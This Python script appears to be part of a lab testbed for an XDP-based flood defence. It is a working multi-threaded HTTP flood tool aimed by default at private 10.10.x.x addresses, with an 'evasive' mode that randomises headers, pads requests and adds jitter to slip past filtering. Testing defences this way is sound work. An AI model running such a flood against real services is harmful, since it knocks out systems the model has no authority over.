#!/usr/bin/env python3
"""HTTP flood live-socket attack agent for OrthoGuard-XDP Phase 1.

Rule 8: live sockets only, persistent per-worker HTTP connections so
each worker's flow accumulates packets in the XDP flow map (a new
connection per request would instead churn flow entries).

- baseline: tight loop of GET / with a Host header only, no sleep.
- evasive: randomized query string and Cookie padding (0-800 extra
  bytes total, variable), rotating User-Agent, and a 0-2 ms jitter
  sleep on ~30% of requests.

--timeout (default 0.5 s) bounds BOTH connect and read on every
socket (http.client timeout covers connect; the live socket also
gets settimeout), so a stalled/dropped victim costs at most ~0.5 s
per request before the per-worker reconnect path runs -- baseline
and evasive modes share this handling (no 5 s stalls).

bytes_sent is an approximation: it counts the request line plus the
Host/User-Agent/Cookie header bytes constructed by this agent (not
http.client's implicit headers or TCP/TLS overhead; this agent is
plain HTTP). responses_completed counts requests whose status line
was read and body fully consumed. SIGTERM/SIGINT stops gracefully
and exactly one JSON object is printed to stdout.
"""

import argparse
import http.client
import json
import random
import signal
import sys
import threading
import time

STOP = threading.Event()

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/123.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
]


def _signal_handler(signum, frame):
    STOP.set()


def build_parser():
    parser = argparse.ArgumentParser(description="HTTP flood attack (live sockets, persistent conns)")
    parser.add_argument("--mode", choices=["baseline", "evasive"], default="baseline")
    parser.add_argument("--duration", type=float, default=20.0)
    parser.add_argument("--workers", type=int, default=4)
    parser.add_argument("--target", default="10.10.2.2")
    parser.add_argument("--port", type=int, default=8080)
    parser.add_argument("--source-ip", default="10.10.1.2")
    parser.add_argument("--seed", type=int, default=42)
    parser.add_argument("--output", default=None)
    parser.add_argument("--timeout", type=float, default=0.5,
                        help="connect and read timeout in seconds (default 0.5)")
    return parser


class Counters:
    def __init__(self):
        self.lock = threading.Lock()
        self.requests_sent = 0
        self.responses_completed = 0
        self.errors = 0
        self.bytes_sent = 0
        self.reconnects = 0

    def note_request(self, approx_bytes):
        with self.lock:
            self.requests_sent += 1
            self.bytes_sent += approx_bytes

    def note_completed(self):
        with self.lock:
            self.responses_completed += 1

    def note_error(self):
        with self.lock:
            self.errors += 1

    def note_reconnect(self):
        with self.lock:
            self.reconnects += 1

    def snapshot(self):
        with self.lock:
            return {
                "requests_sent": self.requests_sent,
                "responses_completed": self.responses_completed,
                "errors": self.errors,
                "bytes_sent": self.bytes_sent,
                "reconnects": self.reconnects,
            }


def approx_request_bytes(path, headers):
    total = len(("GET %s HTTP/1.1\r\n" % path).encode("ascii", errors="ignore"))
    for name, value in headers.items():
        total += len(("%s: %s\r\n" % (name, value)).encode("ascii", errors="ignore"))
    return total


def new_connection(args):
    timeout = float(getattr(args, "timeout", 0.5))
    if timeout <= 0:
        timeout = 0.5
    # http.client applies timeout to connect (socket settimeout before
    # connect) and to subsequent reads on that socket.
    conn = http.client.HTTPConnection(
        args.target, args.port, timeout=timeout,
        source_address=(args.source_ip, 0))
    sock = getattr(conn, "sock", None)
    if sock is not None:
        try:
            sock.settimeout(timeout)
        except Exception:
            pass
    return conn


def worker(idx, args, counters, deadline):
    rng = random.Random(args.seed * 100003 + idx)
    conn = new_connection(args)
    while not STOP.is_set() and time.monotonic() < deadline:
        if args.mode == "baseline":
            path = "/"
            headers = {"Host": args.target}
            jitter = 0.0
        else:
            extra_total = rng.randint(0, 800)
            query_pad = extra_total // 2
            cookie_pad = extra_total - query_pad
            qval = rng.randint(0, 999999999)
            sid = rng.randint(0, 999999999)
            path = "/?q=%d&pad=%s" % (qval, "x" * query_pad)
            headers = {
                "Host": args.target,
                "User-Agent": rng.choice(USER_AGENTS),
                "Cookie": "sid=%d; pad=%s" % (sid, "y" * cookie_pad),
            }
            jitter = rng.uniform(0.0, 0.002) if rng.random() < 0.30 else 0.0

        counters.note_request(approx_request_bytes(path, headers))
        try:
            # Connection timeout was set pre-connect via HTTPConnection;
            # re-assert it on the now-live socket for reads.
            live_sock = getattr(conn, "sock", None)
            if live_sock is not None:
                try:
                    live_sock.settimeout(float(getattr(args, "timeout", 0.5)))
                except Exception:
                    pass
            conn.request("GET", path, headers=headers)
            resp = conn.getresponse()
            resp.read()
            counters.note_completed()
        except (OSError, http.client.HTTPException):
            counters.note_error()
            try:
                conn.close()
            except Exception:
                pass
            conn = new_connection(args)
            counters.note_reconnect()
            # Avoid a pure spin-reconnect burn on a dead victim.
            STOP.wait(0.01)
            continue
        if jitter:
            STOP.wait(jitter)
    try:
        conn.close()
    except Exception:
        pass


def main(argv=None):
    args = build_parser().parse_args(argv)
    if args.timeout is None or float(args.timeout) <= 0:
        print("attack_http_flood: --timeout must be > 0", file=sys.stderr)
        return 2
    signal.signal(signal.SIGTERM, _signal_handler)
    signal.signal(signal.SIGINT, _signal_handler)

    start = time.monotonic()
    deadline = start + args.duration
    counters = Counters()
    threads = []
    for idx in range(args.workers):
        t = threading.Thread(target=worker, args=(idx, args, counters, deadline), daemon=True)
        t.start()
        threads.append(t)
    while not STOP.is_set() and time.monotonic() < deadline:
        STOP.wait(min(0.25, max(0.0, deadline - time.monotonic())))
    STOP.set()
    for t in threads:
        t.join(timeout=6.0)

    snap = counters.snapshot()
    result = {
        "mode": args.mode,
        "duration_s": time.monotonic() - start,
        "workers": args.workers,
        "requests_sent": snap["requests_sent"],
        "responses_completed": snap["responses_completed"],
        "errors": snap["errors"],
        "bytes_sent": snap["bytes_sent"],
        "reconnects": snap["reconnects"],
    }
    if args.output:
        try:
            with open(args.output, "w", encoding="utf-8") as fh:
                json.dump(result, fh, sort_keys=True)
                fh.write("\n")
        except OSError as exc:
            print("attack_http_flood: cannot write --output: %s" % exc, file=sys.stderr)
    print(json.dumps(result, sort_keys=True), flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
